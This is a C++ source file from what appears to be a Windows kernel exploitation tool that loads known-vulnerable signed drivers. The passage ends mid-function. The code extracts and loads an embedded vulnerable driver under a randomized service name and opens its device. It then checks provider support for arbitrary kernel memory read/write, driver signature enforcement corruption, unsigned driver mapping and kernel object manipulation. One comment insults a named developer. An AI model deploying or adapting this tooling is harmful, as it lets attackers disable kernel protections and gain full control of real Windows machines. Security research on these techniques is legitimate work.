/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2020 - 2026
*
*  TITLE:       KDUPROV.CPP
*
*  VERSION:     1.50
*
*  DATE:        22 Sep 2026
*
*  Vulnerable drivers provider abstraction layer.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"
#include "provdb.h"
#include "kduplist.h"
#include "hvdetect.h"
#include "envdetect.h"
#include "provlist.h"

PKDU_DB gProvTable = NULL;
static KDU_DB_SOURCE_TYPE g_KduDbSource = KduDbSourceAuto;
static HINSTANCE g_KduDbModule = NULL;

PKDU_DB_ENTRY KDUProviderToDbEntry(
    _In_ ULONG ProviderId)
{
    if (gProvTable == NULL)
        return NULL;

    ULONG i;

    for (i = 0; i < gProvTable->NumberOfEntries; i++) {
        if (gProvTable->Entries[i].ProviderId == ProviderId)
            return &gProvTable->Entries[i];
    }

    return NULL;
}

/*
* KDUFirmwareToString
*
* Purpose:
*
* Return human readable firmware name.
*
*/
LPCSTR KDUFirmwareToString(
    _In_ FIRMWARE_TYPE Firmware)
{
    switch (Firmware) {
    case FirmwareTypeBios:
        return "FirmwareTypeBios";
    case FirmwareTypeUefi:
        return "FirmwareTypeUefi";
    case FirmwareTypeUnknown:
    default:
        return "FirmwareTypeUnknown";
    }
}

/*
* KDUProvGetActiveDbCount
*
* Purpose:
*
* Return count of providers in the active database.
*
*/
ULONG KDUProvGetActiveDbCount()
{
    if (gProvTable)
        return gProvTable->NumberOfEntries;

    return 0;
}

/*
* KDUProvGetCount
*
* Purpose:
*
* Return count of available providers.
*
*/
ULONG KDUProvGetCount()
{
    return RTL_NUMBER_OF(g_KDUProviders);
}

/*
* KDUProviderSetDbSource
*
* Purpose:
*
* Set preferred providers database source.
*
*/
VOID KDUProviderSetDbSource(
    _In_ KDU_DB_SOURCE_TYPE DbSource
)
{
    g_KduDbSource = DbSource;
}

/*
* KDUProviderGetDbSource
*
* Purpose:
*
* Return current preferred providers database source.
*
*/
KDU_DB_SOURCE_TYPE KDUProviderGetDbSource(
    VOID
)
{
    return g_KduDbSource;
}

/*
* KDUReferenceLoadDB
*
* Purpose:
*
* Return pointer to KDU database.
*
*/
PKDU_DB KDUReferenceLoadDB()
{
    return gProvTable;
}

/*
* KDUProvExtractVulnerableDriver
*
* Purpose:
*
* Extract vulnerable driver from resource.
*
*/
BOOL KDUProvExtractVulnerableDriver(
    _In_ KDU_CONTEXT* Context
)
{
    NTSTATUS ntStatus;
    ULONG    resourceSize = 0, writeBytes;
    ULONG    uResourceId = Context->Provider->LoadData->ResourceId;
    LPWSTR   lpFullFileName = Context->DriverFileName;
    PBYTE    drvBuffer;

    //
    // Extract driver resource to the file.
    //
    drvBuffer = (PBYTE)KDULoadResource(uResourceId,
        Context->ModuleBase,
        &resourceSize,
        PROVIDER_RES_KEY,
        Context->Provider->LoadData->IgnoreChecksum ? FALSE : TRUE);

    if (drvBuffer == NULL) {

        supPrintfEvent(kduEventError,
            "[!] Driver resource id cannot be found %lu\r\n", uResourceId);

        return FALSE;
    }

    printf_s("[+] Extracting vulnerable driver as \"%ws\"\r\n", lpFullFileName);

    writeBytes = (ULONG)supWriteBufferToFile(lpFullFileName,
        drvBuffer,
        resourceSize,
        TRUE,
        FALSE,
        &ntStatus);

    supHeapFree(drvBuffer);

    if (resourceSize != writeBytes) {
        supShowHardError("[!] Unable to extract vulnerable driver", ntStatus);
        return FALSE;
    }

    return TRUE;
}

/*
* KDUProvServiceKeyExists
*
* Purpose:
*
* Check whether a service key with the given name already exists.
*
*/
static BOOL KDUProvServiceKeyExists(
    _In_ LPCWSTR ServiceName
)
{
    WCHAR szKey[MAX_PATH + 64];
    UNICODE_STRING usKey;
    OBJECT_ATTRIBUTES obja;
    HANDLE hKey = NULL;
    NTSTATUS status;

    if (ServiceName == NULL || ServiceName[0] == 0)
        return FALSE;

    if (FAILED(StringCchPrintfW(szKey,
        RTL_NUMBER_OF(szKey),
        DRIVER_REGKEY,
        NT_REG_PREP,
        ServiceName)))
    {
        return TRUE;
    }

    RtlInitUnicodeString(&usKey, szKey);
    InitializeObjectAttributes(&obja, &usKey, OBJ_CASE_INSENSITIVE, NULL, NULL);

    status = NtOpenKey(&hKey, KEY_READ, &obja);
    if (NT_SUCCESS(status)) {
        NtClose(hKey);
        return TRUE;
    }

    //
    // Anything other than a clean "not found" is treated as existing: fail
    // safe instead of taking over a key that cannot be inspected.
    //
    if (status == STATUS_OBJECT_NAME_NOT_FOUND ||
        status == STATUS_OBJECT_PATH_NOT_FOUND)
    {
        return FALSE;
    }

    return TRUE;
}

/*
* KDUProvLoadVulnerableDriver
*
* Purpose:
*
* Load provider vulnerable driver.
*
*/
BOOL KDUProvLoadVulnerableDriver(
    _In_ KDU_CONTEXT* Context
)
{
    BOOL     bLoaded = FALSE;
    BOOL     bCreatedNew = FALSE;
    NTSTATUS ntStatus;

    LPWSTR   lpFullFileName = Context->DriverFileName;
    LPWSTR   lpDriverName = Context->Provider->LoadData->DriverName;


    if (!KDUProvExtractVulnerableDriver(Context))
        return FALSE;

    //
    // Use a random service key instead of the well known name from the
    // providers database. Some providers call this routine twice, keep the
    // first generated name so unload always matches.
    //
    if (Context->ServiceName[0] == 0)
        supRandomHexName(L"s", Context->ServiceName, RTL_NUMBER_OF(Context->ServiceName));

    if (Context->ServiceName[0] == 0) {
        supPrintfEvent(kduEventError,
            "[!] Unable to generate a service key name, abort\r\n");
        supSecurelyDeleteFile(lpFullFileName);
        return FALSE;
    }

    //
    // Load with the randomized service key only. Falling back to the vendor
    // name would overwrite (and later delete) a service key that may belong
    // to an installed vendor driver.
    //
    if (KDUProvServiceKeyExists(Context->ServiceName)) {

        //
        // A key with this random name already exists: do not reuse it, it is
        // not ours to load under or delete.
        //
        supPrintfEvent(kduEventError,
            "[!] Service key \"%ws\" already exists, refusing to reuse it\r\n",
            Context->ServiceName);

        supSecurelyDeleteFile(lpFullFileName);
        return FALSE;
    }

    ntStatus = supLoadDriverEx(Context->ServiceName,
        lpFullFileName,
        FALSE,
        NULL,
        NULL,
        &bCreatedNew);

    if (NT_SUCCESS(ntStatus)) {

        supPrintfEvent(kduEventInformation,
            "[+] Vulnerable driver \"%ws\" loaded\r\n", lpDriverName);

        //
        // Unload on release only when this run created the service key: a
        // pre-existing key means the service is not exclusively ours.
        //
        Context->bLoadedByUs = bCreatedNew;
        Context->bServiceKeyCreated = bCreatedNew;

        if (!bCreatedNew) {
            supPrintfEvent(kduEventWarning,
                "[~] Service key was not created by this run, the driver will not be unloaded on release\r\n");
        }

        bLoaded = TRUE;

    }
    else {

        supShowHardError("[!] Unable to load vulnerable driver", ntStatus);
        supSecurelyDeleteFile(lpFullFileName);
    }

    return bLoaded;
}

/*
* KDUProvIsAlreadyLoaded
*
* Purpose:
*
* Check if provider driver is already loaded by presence of it device object.
*
*/
BOOL KDUProvIsAlreadyLoaded(
    _In_ KDU_CONTEXT* Context
)
{
    LPWSTR lpRootDirectory;
    LPWSTR lpDeviceName = Context->Provider->LoadData->DeviceName;

    switch (Context->Provider->LoadData->ProviderId) {
    case KDU_PROVIDER_DELL_PCDOC:
        lpRootDirectory = (LPWSTR)L"\\GLOBAL??";
        break;
    default:
        lpRootDirectory = (LPWSTR)L"\\Device";
        break;
    }
    return supIsObjectExists(lpRootDirectory, lpDeviceName);
}

/*
* KDUProvStartVulnerableDriver
*
* Purpose:
*
* Load vulnerable driver and return handle for it device or NULL in case of error.
*
*/
BOOL KDUProvStartVulnerableDriver(
    _In_ KDU_CONTEXT* Context
)
{
    BOOL bLoaded = FALSE;

    Context->bLoadedByUs = FALSE;
    Context->bServiceKeyCreated = FALSE;

    //
    // Check if driver already loaded.
    //
    if (KDUProvIsAlreadyLoaded(Context)) {

        supPrintfEvent(kduEventError,
            "[!] Vulnerable driver is already loaded\r\n");

        //
        // The driver belongs to vendor software: open it, but never unload it
        // or delete its service key on release.
        //
        bLoaded = TRUE;
    }
    else {

        //
        // Driver is not loaded, load it.
        //
        bLoaded = KDUProvLoadVulnerableDriver(Context);

    }

    //
    // If driver loaded then open handle for it and run optional callbacks.
    //
    if (bLoaded) {
        KDUProvOpenVulnerableDriverAndRunCallbacks(Context);
    }

    return (Context->DeviceHandle != NULL);
}

/*
* KDUProvOpenVulnerableDriverAndRunCallbacks
*
* Purpose:
*
* Open handle for vulnerable driver and run optional callbacks if they are defined.
*
*/
void KDUProvOpenVulnerableDriverAndRunCallbacks(
    _In_ KDU_CONTEXT* Context
)
{
    HANDLE deviceHandle = NULL;

    //
    // Run pre-open callback (optional).
    //
    if (Context->Provider->Callbacks.PreOpenDriver) {
        printf_s("[+] Executing pre-open callback for given provider\r\n");
        Context->Provider->Callbacks.PreOpenDriver((PVOID)Context);
    }

    NTSTATUS ntStatus = supOpenDriver(Context->Provider->LoadData->DeviceName,
        SYNCHRONIZE | WRITE_DAC | GENERIC_WRITE | GENERIC_READ,
        &deviceHandle);

    if (!NT_SUCCESS(ntStatus)) {

        supShowHardError("[!] Unable to open vulnerable driver", ntStatus);

    }
    else {

        //
        // Log the actual device object name being opened to avoid confusion with service/driver name.
        //
        supPrintfEvent(kduEventInformation,
            "[+] Driver device \"%ws\" has been opened successfully\r\n",
            Context->Provider->LoadData->DeviceName);

        Context->DeviceHandle = deviceHandle;

        //
        // Run post-open callback (optional).
        //
        if (Context->Provider->Callbacks.PostOpenDriver) {

            printf_s("[+] Executing post-open callback for given provider\r\n");

            Context->Provider->Callbacks.PostOpenDriver((PVOID)Context);

        }

    }
}

/*
* KDUProvRemoveServiceKey
*
* Purpose:
*
* Delete a service key created by this process.
*
*/
static VOID KDUProvRemoveServiceKey(
    _In_ LPCWSTR ServiceName
)
{
    WCHAR szKey[MAX_PATH + 64];

    if (ServiceName == NULL || ServiceName[0] == 0)
        return;

    if (SUCCEEDED(StringCchPrintfW(szKey,
        RTL_NUMBER_OF(szKey),
        L"System\\CurrentControlSet\\Services\\%ws",
        ServiceName)))
    {
        supRegDeleteKeyTree(HKEY_LOCAL_MACHINE, szKey);
    }
}

/*
* KDUProvStopVulnerableDriver
*
* Purpose:
*
* Unload previously loaded vulnerable driver.
*
*/
void KDUProvStopVulnerableDriver(
    _In_ KDU_CONTEXT* Context
)
{
    NTSTATUS ntStatus;
    LPCWSTR lpDriverName = NULL;
    LPWSTR lpFullFileName = Context->DriverFileName;
    BOOL bNoUnload;

    //
    // Never touch a driver that was already loaded before this process ran.
    //
    if (!Context->bLoadedByUs) {

        supPrintfEvent(kduEventInformation,
            "[~] Vulnerable driver was not loaded by this process, leaving it intact\r\n");

        return;
    }

    if (Context->ServiceName[0] != 0) {
        lpDriverName = Context->ServiceName;
    }
    else if (Context->Provider->LoadData != NULL) {
        lpDriverName = Context->Provider->LoadData->DriverName;
    }

    if (lpDriverName == NULL || lpDriverName[0] == 0) {

        supPrintfEvent(kduEventError,
            "[!] No service name available to unload the vulnerable driver\r\n");

        return;
    }

    bNoUnload = (Context->Provider->LoadData != NULL) &&
        Context->Provider->LoadData->NoUnloadSupported;

    if (bNoUnload) {

        //
        // The driver cannot be unloaded, but the records created by this run
        // can still be removed: the service key (only when we created it) and
        // the staged image.
        //
        if (Context->bServiceKeyCreated)
            KDUProvRemoveServiceKey(lpDriverName);

        if (lpFullFileName && lpFullFileName[0]) {
            if (!supSecurelyDeleteFile(lpFullFileName)) {
                supPrintfEvent(kduEventWarning,
                    "[~] Staged driver file is still in use, it will remain on disk\r\n");
            }
        }

        Context->ProviderState = StateUnloaded;

        supPrintfEvent(kduEventInformation,
            "[~] This driver does not support unload procedure, reboot PC to get rid of it\r\n");

        return;
    }

    //
    // Delete the service key only when this process created it.
    //
    ntStatus = supUnloadDriver(lpDriverName,
        Context->bServiceKeyCreated ? TRUE : FALSE);

    if (!NT_SUCCESS(ntStatus)) {

        supShowHardError("[!] Unable to unload vulnerable driver", ntStatus);

        //
        // Keep the service key and the staged file: they are the only way to
        // retry the unload. Deleting the key here would leave an unloadable
        // driver resident until the next reboot.
        //
        supPrintfEvent(kduEventWarning,
            "[~] Service key and file kept for a retry (unload the driver and remove them manually)\r\n");
        return;
    }

    supPrintfEvent(kduEventInformation,
        "[+] Vulnerable driver \"%ws\" unloaded\r\n",
        lpDriverName);

    Context->ProviderState = StateUnloaded;

    //
    // Overwrite and remove the staged image once the driver is gone.
    //
    if (supSecurelyDeleteFile(lpFullFileName))
        printf_s("[+] Vulnerable driver file removed\r\n");
}

/*
* KDUProviderPostOpen
*
* Purpose:
*
* Provider post-open driver generic callback.
*
*/
BOOL WINAPI KDUProviderPostOpen(
    _In_ PVOID Param
)
{
    KDU_CONTEXT* Context = (KDU_CONTEXT*)Param;
    PSECURITY_DESCRIPTOR driverSD = NULL;

    PACL defaultAcl = NULL;
    HANDLE deviceHandle;

    deviceHandle = Context->DeviceHandle;

    //
    // Check if we need to forcebly set SD.
    //
    if (Context->Provider->LoadData->NoForcedSD == FALSE) {

        //
        // At least make less mess.
        // However if driver author is an idiot just like Unwinder, it won't much help.
        //
        NTSTATUS ntStatus;

        ntStatus = supCreateSystemAdminAccessSD(&driverSD, &defaultAcl);

        if (NT_SUCCESS(ntStatus)) {

            ntStatus = NtSetSecurityObject(deviceHandle,
                DACL_SECURITY_INFORMATION,
                driverSD);

            if (!NT_SUCCESS(ntStatus)) {

                supShowHardError("[!] Unable to set driver device security descriptor", ntStatus);

            }
            else {
                printf_s("[+] Driver device security descriptor set successfully\r\n");
            }

            if (defaultAcl) supHeapFree(defaultAcl);
            supHeapFree(driverSD);

        }
        else {

            supShowHardError("[!] Unable to allocate security descriptor", ntStatus);

        }

    }

    //
    // Remove WRITE_DAC from result handle.
    //
    HANDLE strHandle = NULL;
    NTSTATUS ntStatus;

    ntStatus = NtDuplicateObject(NtCurrentProcess(),
        deviceHandle,
        NtCurrentProcess(),
        &strHandle,
        SYNCHRONIZE | GENERIC_WRITE | GENERIC_READ,
        0,
        0);

    if (NT_SUCCESS(ntStatus)) {
        NtClose(deviceHandle);
        deviceHandle = strHandle;
    }
    else {
        supShowHardError("[!] Unable to narrow driver device handle access", ntStatus);
    }

    Context->DeviceHandle = deviceHandle;

    return (deviceHandle != NULL);
}


/*
* KDUOpenProcess
*
* Purpose:
*
* Provider wrapper for OpenProcess routine.
*
*/
_Success_(return != FALSE)
BOOL WINAPI KDUOpenProcess(
    _In_ struct _KDU_CONTEXT* Context,
    _In_ HANDLE ProcessId,
    _In_ ACCESS_MASK DesiredAccess,
    _Out_ PHANDLE ProcessHandle
)
{
    BOOL bResult = FALSE;
    KDU_PROVIDER* prov = Context->Provider;

    __try {

        bResult = prov->Callbacks.OpenProcess(Context->DeviceHandle,
            ProcessId,
            DesiredAccess,
            ProcessHandle);

    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        SetLastError(GetExceptionCode());
        return FALSE;
    }
    return bResult;
}

/*
* KDUProviderValidateDb
*
* Purpose:
*
* Validate providers database version and table.
*
*/
static BOOL KDUProviderValidateDb(
    _In_ LPCSTR DbName,
    _In_ KDU_DB_VERSION * VersionInfo,
    _In_ PKDU_DB ProviderTable
)
{
    if (VersionInfo == NULL) {
        supPrintfEvent(kduEventError,
            "[!] %s version data not found\r\n",
            DbName);
        return FALSE;
    }

    if (VersionInfo->MajorVersion != KDU_VERSION_MAJOR ||
        VersionInfo->MinorVersion != KDU_VERSION_MINOR ||
        VersionInfo->Revision != KDU_VERSION_REVISION ||
        VersionInfo->Build != KDU_VERSION_BUILD)
    {
        supPrintfEvent(kduEventError,
            "[!] %s has wrong version, expected %lu.%lu.%lu.%lu, got %lu.%lu.%lu.%lu\r\n",
            DbName,
            KDU_VERSION_MAJOR,
            KDU_VERSION_MINOR,
            KDU_VERSION_REVISION,
            KDU_VERSION_BUILD,
            VersionInfo->MajorVersion,
            VersionInfo->MinorVersion,
            VersionInfo->Revision,
            VersionInfo->Build);

        return FALSE;
    }

    if (ProviderTable == NULL || ProviderTable->Entries == NULL || ProviderTable->NumberOfEntries == 0) {
        supPrintfEvent(kduEventError,
            "[!] %s table is invalid\r\n",
            DbName);
        return FALSE;
    }

    //
    // Bound the entry count and validate every entry: a corrupted or crafted
    // database must not be able to index outside the provider table or hand
    // half-initialized metadata to the loader.
    //
    if (ProviderTable->NumberOfEntries > KDUProvGetCount()) {
        supPrintfEvent(kduEventError,
            "[!] %s has too many entries (%lu, max %lu)\r\n",
            DbName,
            ProviderTable->NumberOfEntries,
            KDUProvGetCount());
        return FALSE;
    }

    for (ULONG i = 0; i < ProviderTable->NumberOfEntries; i++) {

        PKDU_DB_ENTRY entry = &ProviderTable->Entries[i];

        if (entry->ProviderId >= KDUProvGetCount() ||
            entry->VictimId >= KDU_VICTIM_MAX ||
            entry->ResourceId == 0 ||
            entry->SupportedShellFlags == 0 ||
            entry->DriverName == NULL ||
            entry->DriverName[0] == 0 ||
            entry->DeviceName == NULL ||
            entry->DeviceName[0] == 0)
        {
            supPrintfEvent(kduEventError,
                "[!] %s entry %lu is invalid (provider %lu, resource %lu)\r\n",
                DbName,
                i,
                entry->ProviderId,
                entry->ResourceId);
            return FALSE;
        }
    }

    printf_s("[+] Database %s version is OK\r\n", DbName);

    return TRUE;
}

/*
* KDUProviderResolveDbPath
*
* Purpose:
*
* Resolve and validate the external database path.
*
* The path may come from an environment variable, so it is treated as
* untrusted input: only an absolute local file path is accepted, UNC/device
* paths and reparse points are rejected. Without an override the database is
* looked up next to this executable, never in the current directory.
*
*/
static BOOL KDUProviderResolveDbPath(
    _Out_writes_(cchPath) LPWSTR Path,
    _In_ SIZE_T cchPath)
{
    DWORD cch;
    DWORD attrs;
    WCHAR szModule[MAX_PATH + 1];

    if (Path == NULL || cchPath < MAX_PATH)
        return FALSE;

    Path[0] = 0;

    cch = GetEnvironmentVariableW(L"HWIDLOAD_DB", Path, (DWORD)cchPath);

    if (cch == 0) {

        cch = GetModuleFileNameW(NULL, szModule, RTL_NUMBER_OF(szModule));
        if (cch == 0 || cch >= RTL_NUMBER_OF(szModule))
            return FALSE;

        for (SIZE_T i = cch; i > 0; i--) {
            if (szModule[i - 1] == L'\\') {
                szModule[i - 1] = 0;
                break;
            }
        }

        if (FAILED(StringCchPrintfW(Path, cchPath, L"%ws\\%ws", szModule, DRV64DLL)))
            return FALSE;
    }
    else if (cch >= cchPath) {

        //
        // The environment value did not fit: refuse it instead of silently
        // loading a different file.
        //
        return FALSE;
    }

    //
    // Accept only an absolute drive-letter path. This rejects UNC paths,
    // device namespace paths and relative paths.
    //
    if (Path[1] != L':' || Path[2] != L'\\' ||
        !((Path[0] >= L'A' && Path[0] <= L'Z') ||
            (Path[0] >= L'a' && Path[0] <= L'z')))
    {
        return FALSE;
    }

    attrs = GetFileAttributesW(Path);
    if (attrs == INVALID_FILE_ATTRIBUTES)
        return FALSE;

    if (attrs & (FILE_ATTRIBUTE_DIRECTORY | FILE_ATTRIBUTE_REPARSE_POINT))
        return FALSE;

    if (GetDriveTypeW(Path) == DRIVE_REMOTE)
        return FALSE;

    return TRUE;
}

/*
* KDUProviderLoadExternalDb
*
* Purpose:
*
* Load providers database from external drv64.dll.
*
*/
static HINSTANCE KDUProviderLoadExternalDb(
    _Out_ PKDU_DB * ProviderTable
)
{
    HINSTANCE hInstance;
    KDU_DB_VERSION* pVersionInfo;
    PKDU_DB pTable;
    WCHAR szDbPath[MAX_PATH * 2];
    LPCWSTR lpDbPath = NULL;

    *ProviderTable = NULL;

    //
    // The database path is validated before it reaches the loader.
    //
    if (!KDUProviderResolveDbPath(szDbPath, RTL_NUMBER_OF(szDbPath))) {
        supPrintfEvent(kduEventError,
            "[!] Drivers database path is missing or not trusted, abort\r\n");
        return NULL;
    }

    lpDbPath = szDbPath;

    SetDllDirectory(NULL);
    hInstance = LoadLibraryExW(lpDbPath, NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (hInstance == NULL)
        return NULL;

    printf_s("[+] Drivers database \"%ws\" loaded at 0x%p\r\n", lpDbPath, hInstance);

    pVersionInfo = (KDU_DB_VERSION*)GetProcAddress(hInstance, "gVersion");
    pTable = (PKDU_DB)GetProcAddress(hInstance, "gProvTable");

    if (!KDUProviderValidateDb("DBEXT", pVersionInfo, pTable)) {
        FreeLibrary(hInstance);
        return NULL;
    }

    *ProviderTable = pTable;
    return hInstance;
}

/*
* KDUProviderLoadEmbeddedDb
*
* Purpose:
*
* Initialize providers database from Hamakaze embedded data.
*
*/
static HINSTANCE KDUProviderLoadEmbeddedDb(
    _Out_ PKDU_DB * ProviderTable
)
{
    HINSTANCE hInstance;

    *ProviderTable = NULL;
    hInstance = GetModuleHandle(NULL);

    if (!KDUProviderValidateDb("DBEMB",
        &gVersionEmbedded,
        &gProvTableEmbedded))
    {
        return NULL;
    }

    printf_s("[+] Embedded drivers database selected, module 0x%p\r\n", hInstance);

    *ProviderTable = &gProvTableEmbedded;
    return hInstance;
}

/*
* KDUProviderLoadDB
*
* Purpose:
*
* Load drivers database file or use embedded providers database.
*
*/
HINSTANCE KDUProviderLoadDB(
    VOID
)
{
    HINSTANCE hInstance;
    PKDU_DB providerTable;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    hInstance = NULL;
    providerTable = NULL;

    do {

        if (g_KduDbModule != NULL && gProvTable != NULL) {
            hInstance = g_KduDbModule;
            break;
        }

        switch (g_KduDbSource) {

        case KduDbSourceExternalDll:

            hInstance = KDUProviderLoadExternalDb(&providerTable);
            break;

        case KduDbSourceEmbedded:

            hInstance = KDUProviderLoadEmbeddedDb(&providerTable);
            break;

        case KduDbSourceAuto:
        default:

            hInstance = KDUProviderLoadExternalDb(&providerTable);
            if (hInstance == NULL) {
                // Fall back to embedded providers database when external DLL is unavailable.
                hInstance = KDUProviderLoadEmbeddedDb(&providerTable);
            }
            break;
        }

        if (hInstance == NULL || providerTable == NULL) {
            if (g_KduDbSource == KduDbSourceExternalDll) {
                supShowWin32Error("[!] Cannot load drivers database", GetLastError());
            }
            else if (g_KduDbSource == KduDbSourceAuto) {
                supPrintfEvent(kduEventError,
                    "[!] No usable drivers database (external and embedded both failed), abort\r\n");
            }
            hInstance = NULL;
            break;
        }

        g_KduDbModule = hInstance;
        gProvTable = providerTable;

    } while (FALSE);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return hInstance;
}

/*
* KDUProviderUnloadDB
*
* Purpose:
*
* Release the external providers database and forget its table. The caller is
* responsible for removing the database file once the module is unloaded.
*
*/
VOID KDUProviderUnloadDB(
    VOID
)
{
    //
    // Drop every reference into the database before the module goes away:
    // otherwise g_KDUProviders keeps pointers into unmapped memory.
    //
    for (ULONG i = 0; i < KDUProvGetCount(); i++)
        g_KDUProviders[i].LoadData = NULL;

    if (g_KduDbModule && g_KduDbModule != GetModuleHandle(NULL))
        FreeLibrary(g_KduDbModule);

    g_KduDbModule = NULL;
    gProvTable = NULL;
}

BOOL KDUpRwHandlersAreSet(
    _In_opt_ PVOID ReadHandler,
    _In_opt_ PVOID WriteHandler
)
{
    if (ReadHandler == NULL ||
        WriteHandler == NULL)
    {

        supPrintfEvent(kduEventError, "[!] Abort: selected provider does not support arbitrary kernel read/write or\r\n"\
            "\tinterface is not implemented for these methods.\r\n");

        return FALSE;

    }

    return TRUE;
}

/*
* KDUProviderVerifyActionType
*
* Purpose:
*
* Verify key provider functionality.
*
*/
BOOL KDUProviderVerifyActionType(
    _In_ KDU_PROVIDER * Provider,
    _In_ KDU_ACTION_TYPE ActionType)
{
    BOOL bResult = TRUE;

#ifdef _DEBUG
    DbgPrint("KDUProviderVerifyActionType bypassed\r\n");
    return TRUE;
#endif

    //
    // Check mixed settings.
    //
    if (Provider->LoadData->PreferPhysical && Provider->LoadData->PreferVirtual) {
        supPrintfEvent(kduEventError,
            "[!] Abort: provider flags PreferPhysical and PreferVirtual cannot be combined\r\n");
        return FALSE;
    }

    // 1st check the relevant primitives
    switch (ActionType) {

    case ActionTypeMapDriver:
    case ActionTypeDKOM:
    case ActionTypeDSECorruption:

        //
        // Check if we can translate.
        //
        if (Provider->LoadData->RootTableFromLowStub && Provider->Callbacks.VirtualToPhysical == NULL) {

            supPrintfEvent(kduEventError, "[!] Abort: selected provider does not support memory translation or\r\n"\
                "\tinterface is not implemented for these methods.\r\n");

            return FALSE;
        }

        if (Provider->LoadData->PreferPhysical || Provider->LoadData->PhysMemoryBruteForce) {

            //
            // Driver must have at least something defined.
            //
            BOOL bFirstTry = TRUE, bSecondTry = TRUE;

            if (Provider->Callbacks.ReadPhysicalMemory == NULL ||
                Provider->Callbacks.WritePhysicalMemory == NULL)
            {
                bFirstTry = FALSE;
            }

            if (Provider->Callbacks.ReadKernelVM == NULL ||
                Provider->Callbacks.WriteKernelVM == NULL)
            {
                bSecondTry = FALSE;
            }

            if (bFirstTry == FALSE && bSecondTry == FALSE) {
                supPrintfEvent(kduEventError, "[!] Abort: selected provider does not support arbitrary kernel read/write or\r\n"\
                    "\tinterface is not implemented for these methods.\r\n");
                return FALSE;
            }

        }

        break;

    case ActionTypeDumpProcess:

        if (Provider->Callbacks.OpenProcess == NULL) {

            supPrintfEvent(kduEventError, "[!] Abort: selected provider does not support arbitrary process handle acquisition or\r\n"\
                "\tinterface is not implemented for this method.\r\n");
            return FALSE;

        }

        break;

    case ActionTypeOpenProcessHandle:
        break;
        // the OpenProcess action may need Callbacks.OpenProcess, Callbacks.ReadKernelVM && Callbacks.WriteKernelVM, neither, or both
        // this depends on the protection and context when running KDU, so only check on runtime, skip here (do not forget to check on runtime!)

    default:
        break;
    }

    // 2nd set callbacks
    switch (ActionType) {

    case ActionTypeDKOM:

        //
        // Check if we can read/write.
        //

        if (Provider->LoadData->PreferPhysical) {

            if (!KDUpRwHandlersAreSet(
                (PVOID)Provider->Callbacks.ReadPhysicalMemory,
                (PVOID)Provider->Callbacks.WritePhysicalMemory))
            {
                bResult = FALSE;
            }

        }
        else {

            if (!KDUpRwHandlersAreSet(
                (PVOID)Provider->Callbacks.ReadKernelVM,
                (PVOID)Provider->Callbacks.WriteKernelVM))
            {
                bResult = FALSE;
            }

        }

        break;

    case ActionTypeMapDriver:

        //
        // Check if we can map.
        //
        if (Provider->Callbacks.MapDriver == NULL) {

            supPrintfEvent(kduEventError, "[!] Abort: selected provider does not support driver mapping or\r\n"\
                "\tinterface is not implemented for these methods.\r\n");

            bResult = FALSE;

        }

        break;

    case ActionTypeDSECorruption:

        //
        // Check if we have DSE control callback set.
        //
        if ((PVOID)Provider->Callbacks.ControlDSE == NULL) {

            supPrintfEvent(kduEventError,
                "[!] Abort: selected provider does not support changing DSE values or\r\n"\
                "\tinterface is not implemented for this method.\r\n");

            bResult = FALSE;

        }
        break;

    default:
        break;
    }

    return bResult;
}

VOID KDUFallBackOnLoad(
    _Inout_ PKDU_CONTEXT * Context
)
{
    PKDU_CONTEXT ctx = *Context;

    if (ctx->DeviceHandle)
        NtClose(ctx->DeviceHandle);

    if (ctx->Provider->Callbacks.StopVulnerableDriver)
        ctx->Provider->Callbacks.StopVulnerableDriver(ctx);

    if (ctx->DriverFileName)
        supHeapFree(ctx->DriverFileName);

    supHeapFree(ctx);
    *Context = NULL;
}

BOOL KDUIsSupportedShell(
    _In_ ULONG ShellCodeVersion,
    _In_ ULONG ProviderFlags)
{
    ULONG value;
    switch (ShellCodeVersion) {
    case KDU_SHELLCODE_V1:
        value = KDUPROV_SC_V1;
        break;
    case KDU_SHELLCODE_V2:
        value = KDUPROV_SC_V2;
        break;
    case KDU_SHELLCODE_V3:
        value = KDUPROV_SC_V3;
        break;
    case KDU_SHELLCODE_V4:
        value = KDUPROV_SC_V4;
        break;
    default:
        return FALSE;
    }

    return ((ProviderFlags & value) > 0);
}

/*
* KDUEnsureProviderIdValid
*
* Purpose:
*
* Ensure supplied Provider id is supported.
*
*/
ULONG KDUEnsureProviderIdValid(
    _In_ ULONG ProviderId
)
{
    if (ProviderId >= KDUProvGetCount()) {

        supPrintfEvent(kduEventError,
            "[!] Invalid provider id %lu specified, default will be used (%lu)\r\n",
            ProviderId,
            KDU_PROVIDER_DEFAULT);

        return KDU_PROVIDER_DEFAULT;
    }

    return ProviderId;
}

/*
* KDUProviderCreate
*
* Purpose:
*
* Create Provider to work with it.
*
*/
PKDU_CONTEXT WINAPI KDUProviderCreate(
    _In_ ULONG ProviderId,
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber,
    _In_ ULONG ShellCodeVersion,
    _In_ KDU_ACTION_TYPE ActionType
)
{
    ULONG victimId, providerId;
    HINSTANCE moduleBase;
    KDU_CONTEXT* Context = NULL;
    KDU_DB_ENTRY* provLoadData = NULL;
    KDU_PROVIDER* prov;
    NTSTATUS ntStatus;

    FIRMWARE_TYPE fmwType;

    FUNCTION_ENTER_MSG(__FUNCTION__);

    do {
        providerId = KDUEnsureProviderIdValid(ProviderId);

        //
        // Check Hypervisor presence.
        //
        KDUDetectHypervisor();

        //
        // Check environment.
        //
        KDUDetectEnvironment();

        //
        // Load drivers DB.
        //
        moduleBase = KDUProviderLoadDB();
        if (moduleBase == NULL) {
            break;
        }

        //
        // Load provider data.
        //
        provLoadData = KDUProviderToDbEntry(providerId);
        if (provLoadData == NULL) {

            //
            // Never silently substitute the default provider: it is a
            // different vulnerable driver with a different trust profile.
            //
            supPrintfEvent(kduEventError,
                "[!] Provider id %lu is not present in the active database, abort\r\n",
                providerId);

            break;
        }

        //
        // Reject incomplete entries: this is what an empty embedded database
        // looks like and it must not be mistaken for a working provider.
        //
